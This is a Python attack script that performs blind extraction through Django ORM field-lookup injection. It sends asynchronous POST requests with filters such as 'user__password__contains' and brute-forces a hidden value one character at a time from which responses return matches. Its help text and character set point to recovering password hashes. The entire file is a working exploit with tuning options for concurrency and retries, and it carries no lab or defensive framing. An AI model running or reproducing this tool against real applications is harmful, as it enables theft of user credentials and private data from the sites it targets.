import asyncio, string, argparse, aiohttp

async def check_substring(session, semaphore, url, field, test_value, extra_filters, retries=3):
    payload = {**extra_filters, field: test_value}

    for attempt in range(retries):
        try:
            async with semaphore:
                async with session.post(url, json=payload) as response:
                    try:
                        results = await response.json(content_type=None)
                    except Exception:
                        return None  # non-JSON response, treat as no match

            if isinstance(results, list) and len(results) > 0:
                return test_value
            return None

        except (aiohttp.ClientError, asyncio.TimeoutError):
            if attempt < retries - 1:
                await asyncio.sleep(0.5 * (attempt + 1))  # backoff: 0.5s, 1s
                continue
            return None  # give up on this candidate after retries, don't crash

    return None

async def search_candidates(session, semaphore, url, field, candidates, extra_filters):
    tasks = [asyncio.create_task(check_substring(session, semaphore, url, field, c, extra_filters)) for c in candidates]
    matched = None
    for completed in asyncio.as_completed(tasks):
        result = await completed
        if result:
            matched = result
            break
    for t in tasks:
        if not t.done(): t.cancel()
    await asyncio.gather(*tasks, return_exceptions=True)
    return matched

async def extract(url, field, known_prefix, extra_filters, charset, concurrency, delay):
    semaphore = asyncio.Semaphore(concurrency)
    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as session:
        value = known_prefix
        while True:
            candidates = [value + c for c in charset]
            matched = await search_candidates(session, semaphore, url, field, candidates, extra_filters)
            if not matched:
                break
            value = matched
            print("progress:", value)
            if delay: await asyncio.sleep(delay)
    return value

if __name__ == "__main__":
    p = argparse.ArgumentParser(description="Blind extraction via Django ORM field lookup injection")
    p.add_argument("-u", "--url", required=True)
    p.add_argument("-f", "--field", required=True, help="e.g. user__password__contains")
    p.add_argument("-p", "--prefix", default="")
    p.add_argument("-c", "--concurrency", type=int, default=20)
    p.add_argument("-d", "--delay", type=float, default=0)
    p.add_argument("--filter","--field_known", action="append", default=[], help="extra filter as key=value")
    args = p.parse_args()
    extra = dict(f.split("=", 1) for f in args.filter)
    charset = string.ascii_letters + string.digits + "$/=+._-"
    result = asyncio.run(extract(args.url, args.field, args.prefix, extra, charset, args.concurrency, args.delay))
    print("Final value:", result)